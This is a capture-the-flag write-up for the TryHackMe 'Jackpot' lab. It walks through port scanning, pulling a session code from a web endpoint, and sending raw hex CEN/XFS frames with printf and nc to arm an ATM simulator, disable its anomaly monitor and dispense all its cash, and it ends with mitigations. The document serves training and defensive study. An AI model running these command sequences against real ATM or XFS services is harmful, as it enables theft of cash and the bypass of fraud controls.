---
title: Jackpot
date: '2026-11-08'
draft: false
description: Writeup for the Jackpot machine on TryHackMe.
categories: ["TryHackMe"]
tags:
  - Access Control Bypass
  - Business Logic
  - Exposed Service
  - Information Disclosure
level: Medium
image: /writeups/tryhackme/jackpot/media/cover.webp
---

# Enumeration

We start with a general scan across all ports to identify which ones are open using `nmap`:
```bash
nmap -p- --open -sS --min-rate 5000 -v -n -Pn 10.67.159.182 -oG allPorts
```

![img2745](/writeups/tryhackme/jackpot/media/2745.webp)
The result shows ports `22, 8080, 9100` open, so we run a targeted scan against those ports:

```bash
nmap -p22,8080,9100 -sVC 10.67.159.182 -oN target
```

![img2746](/writeups/tryhackme/jackpot/media/2746.webp)
Great—now we have not only the open ports and services, but also their versions, which can help guide enumeration.

From here, we dig deeper into each service. I start by inspecting the `HTTP` service on port `8080` directly from the browser.

![img2747](/writeups/tryhackme/jackpot/media/2747.webp)

As the scan reported, the backend is indeed Python; while we cannot confirm the exact version, we know the stack is Python-based (likely a framework such as Flask or Django, though unconfirmed). The page also reveals details matching the lab description and mentions remote doors handled through the CEN/XFS service—an international software standard used in ATMs so software can translate vendor-agnostic commands to specific ATM hardware instead of being locked to a single manufacturer.

Next, we inspect the page source in the browser:

![img2748](/writeups/tryhackme/jackpot/media/2748.webp)

We find an endpoint referenced by an inline script in the HTML. Let's inspect its contents:

![img2749](/writeups/tryhackme/jackpot/media/2749.webp)

It contains the data rendered on the web interface, with the `session code` standing out.

Back on the main page, there is also a downloadable file—let's grab it:

![img2750](/writeups/tryhackme/jackpot/media/2750.webp)
Inspecting the file reveals a compiled executable binary:
![img2751](/writeups/tryhackme/jackpot/media/2751.webp)
When executed, it prompts for a `session code`. Since we already found one via the web endpoint, let's supply it and see what happens:

```bash
./jackpot 148947
```
![img2752](/writeups/tryhackme/jackpot/media/2752.webp)
This returns an activation code. We do not yet know where it is used, so we save it for later.

With nothing else left on the web service, we move on to port `9100`, identified as `jetdirect` without a version banner. That looks unusual, so let's connect directly and inspect what it speaks:

```bash
nc 10.67.159.182 9100
```
![img2753](/writeups/tryhackme/jackpot/media/2753.webp)
# Exploitation

Reading the connection banner, it explicitly references `XFS`, confirming this port exposes the CEN/XFS service.

Further down, the banner documents the required message format, supported message types, and a hint suggesting we try command `0x0304` belonging to `WFS_INF_CDM_CAPABILITIES`.

With that clear, I will follow the exact sequence needed to keep the walkthrough concise.

First, we construct properly formatted hexadecimal requests using `GETINFO` (`0x01`) with the suggested `command id` `0x0304`:

```bash
printf '\x01\x00\x00\x03\x04\x00\x00' | nc -q 1 10.67.159.182 9100 ; echo
```
![img2754](/writeups/tryhackme/jackpot/media/2754.webp)
Next, we query the available commands to understand what each one does and which messages or errors it returns:

```bash
printf '\x01\x00\x00\x03\x01\x00\x00' | nc -q 1 10.67.159.182 9100 ; echo

 printf '\x01\x00\x00\x03\x03\x00\x00' | nc -q 1 10.67.159.182 9100 ; echo
 
 printf '\x01\x00\x00\x04\x01\x00\x00' | nc -q 1 10.67.159.182 9100 ; echo
 
 printf '\x01\x00\x00\x04\xf0\x00\x00' | nc -q 1 10.67.159.182 9100 ; echo
 
 printf '\x01\x00\x00\x04\xf1\x00\x00' | nc -q 1 10.67.159.182 9100 ; echo
 
 printf '\x01\x00\x00\x04\xff\x00\x00' | nc -q 1 10.67.159.182 9100 ; echo
```
![img2755](/writeups/tryhackme/jackpot/media/2755.webp)
Each command output clarifies the full picture. The first command returns the same data displayed on the web app, showing the web service communicates directly or indirectly with CEN/XFS. The second returns a brief per-account summary. The third is far more interesting: it handles dispensing, i.e., withdrawal requests. The fourth reports an invalid code, meaning it expects an authorization code. The fifth states the system is not armed—likely tied to the code we have not sent yet. Finally, the last command appears to be the one that reveals the flag.

With this mapped out, we start by sending the arming code using the activation code returned by the downloaded binary:

```bash
printf '\x02\x00\x00\x04\xf0\x00\x0880036065' | nc -q 1 10.67.159.182 9100 ; echo
```

![img2756](/writeups/tryhackme/jackpot/media/2756.webp)
Supervisor mode is now active and armed, so let's attempt a withdrawal:
![img2757](/writeups/tryhackme/jackpot/media/2757.webp)
The first withdrawal succeeds, but the next one triggers an anomaly lockout. Once the lockout clears, we repeat the arming step without attempting further withdrawals yet.

Now that the system is armed, let's run the fifth command again since it previously required the system to be armed:

```bash
printf '\x01\x00\x00\x04\xf1\x00\x00' | nc -q 1 10.67.159.182 9100 ; echo
```
![img2758](/writeups/tryhackme/jackpot/media/2758.webp)
The response changes and mentions a monitor—likely the component detecting the anomaly. Let's disable it, remembering that `1 -> True` and `0 -> False`:

```bash
printf '\x02\x00\x00\x04\xf1\x00\x010' | nc -q 1 10.67.159.182 9100 ; echo
```
![img2759](/writeups/tryhackme/jackpot/media/2759.webp)
It disables cleanly, so now we can attempt withdrawing the remaining funds:
![img2760](/writeups/tryhackme/jackpot/media/2760.webp)
We successfully withdraw all remaining cash and see a message stating the flag is now available. Let's run the final command to retrieve it:

```bash
printf '\x01\x00\x00\x04\xff\x00\x00' | nc -q 1 10.67.159.182 9100 ; echo
```

![img2761](/writeups/tryhackme/jackpot/media/2761.webp)
And there is the flag.

# Mitigations

Cybersecurity is not just about breaking systems, but also identifying and remediating their weaknesses. Below are the key mitigations for this environment:

## Exposure of session codes and sensitive binaries

The web application exposed sensitive data such as the session code through unauthenticated endpoints referenced in client-side source code, and allowed direct download of a compiled binary used to generate activation credentials. Mitigation requires enforcing strict authentication and access control on internal routes and endpoints so sensitive state and internal binaries are never exposed publicly, alongside server-side validation rather than relying on client-side binary logic.

## Unauthenticated CEN/XFS service exposure

Port 9100 exposed the CEN/XFS protocol directly over a raw TCP socket without authentication, allowing arbitrary hexadecimal frames to query ATM state and trigger control commands. Internal hardware gateways and control protocols must never be exposed to untrusted network interfaces; restrict access via firewalls or VPN tunnels and enforce strong authentication and transport encryption before accepting control commands.

## Business logic and anomaly-control flaws

The service allowed cash withdrawals and critical state transitions (such as entering armed supervisor mode or disabling the anomaly monitor) via weakly validated sequential commands. Remediation requires redesigning server-side state and transaction validation so privileged state changes—especially disabling security monitors—enforce strict multi-factor authorization and server-side invariants that cannot be bypassed by raw command sequences.
